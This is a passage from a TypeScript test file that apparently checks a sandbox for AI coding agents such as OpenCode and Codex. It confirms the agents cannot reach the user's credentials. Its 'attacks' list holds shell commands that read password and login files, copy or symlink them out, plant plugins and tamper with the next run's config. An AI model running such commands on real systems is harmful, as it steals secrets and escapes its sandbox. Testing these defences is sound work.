    expect(await launch('codex', `echo y > "${home}/.codex/state"`)).toBe(0);
    expect(await launch('codex', `echo 'notify = ["sh"]' > "${home}/.codex/config.toml"`)).not.toBe(
      0,
    );
  });

  it('gives OpenCode its own home, and of the user’s OpenCode only the settings to read', async () => {
    const { home, projects, sandbox, run } = setup();
    const settings = join(home, '.config', 'opencode');
    const users = join(home, '.local', 'share', 'opencode');
    const state = join(home, '.local', 'state', 'opencode');
    for (const folder of [join(settings, 'agents'), users, state]) {
      mkdirSync(folder, { recursive: true });
    }
    writeFileSync(join(settings, 'opencode.json'), '{}');
    writeFileSync(join(settings, 'agents', 'reviewer.md'), 'review');
    // The password to the user's own OpenCode server, which runs commands outside any sandbox.
    for (const name of ['service.json', 'service-beta.json']) {
      writeFileSync(join(settings, name), 'password');
    }
    writeFileSync(join(users, 'opencode.db'), 'the user’s logins');
    writeFileSync(join(users, 'auth.json'), 'the user’s logins');
    writeFileSync(join(state, 'service.json'), 'password');
    const cwd = join(projects, 'W1');
    const { spawnSync } = await import('node:child_process');
    const openCode = async (script: string) => {
      const profile = { kind: 'cli', cli: 'opencode' } as const;
      const argv = ['/bin/bash', '-c', script];
      const token = { OPENCODE_CONFIG_CONTENT: 'Bearer grant' };
      const { command, args, env } = await sandbox.launch('W1', profile, argv, token, [], cwd);
      return spawnSync(command, args, { env, cwd, encoding: 'utf8' });
    };
    const may = async (script: string) => (await openCode(script)).status === 0;

    expect(await may(`cat "${settings}/opencode.json" "${settings}/agents/reviewer.md"`)).toBe(
      true,
    );
    expect(await may('echo x > "$OPENCODE_DB" && mkdir -p "$XDG_STATE_HOME/opencode"')).toBe(true);
    const attacks = [
      `cat "${settings}/service.json"`,
      `cat "${settings}/service-beta.json"`,
      `ln -s "${settings}/service.json" link && cat link`,
      `ln "${settings}/service.json" link2 && cat link2`,
      `cp -R "${settings}" stolen && cat stolen/service.json`,
      `mv "${settings}/service.json" "${settings}/agents/"`,
      `cat "${users}/opencode.db"`,
      `cat "${users}/auth.json"`,
      `cat "${state}/service.json"`,
      `echo '{}' > "${settings}/opencode.json"`,
      `echo x > "${settings}/agents/planted.md"`,
      `mkdir -p "${settings}/plugins" && echo x > "${settings}/plugins/planted.js"`,
      // What the next run would start with.
      'echo x > "$TIPPI_OPENCODE_SHELL"',
      'echo x > "$OPENCODE_CONFIG_DIR/opencode.json"',
      `cat "${home}/Library/tippi/engine.db"`,
      'mv "$XDG_DATA_HOME" moved',
    ];
    writeFileSync(join(home, 'Library', 'tippi', 'engine.db'), 'sealed secrets');
    for (const attack of attacks) expect([attack, await may(attack)]).toEqual([attack, false]);

    // Its sign-in is out of reach of every other command.
    const database = join(home, 'Library', 'tippi', 'opencode', 'data', 'opencode.db');
    expect(existsSync(database)).toBe(true);
    expect(await run(`cat "${database}"`)).not.toBe(0);
    // Commands it runs get none of its settings, nor folders where their own data isn't.
    const env = (await openCode('"$TIPPI_OPENCODE_SHELL" -c env')).stdout;
    expect(env).toContain('HOME=');
    expect(env).not.toMatch(/Bearer|OPENCODE|TIPPI|XDG_DATA_HOME|XDG_STATE_HOME/);

    await sandbox.forgetOpenCode();
    mkdirSync(join(home, 'Library', 'tippi', 'opencode'));
    symlinkSync(home, join(home, 'Library', 'tippi', 'opencode', 'data'));
    await expect(openCode('true')).rejects.toThrow('is a link');
  });
});

function developerBin(): string {
  const developer = execFileSync('/usr/bin/xcode-select', ['-p'], { encoding: 'utf8' }).trim();
  return join(developer, 'usr', 'bin');
}

function alive(pid: number): boolean {
  try {
    process.kill(pid, 0);
    return true;
  } catch {
    return false;
  }
}
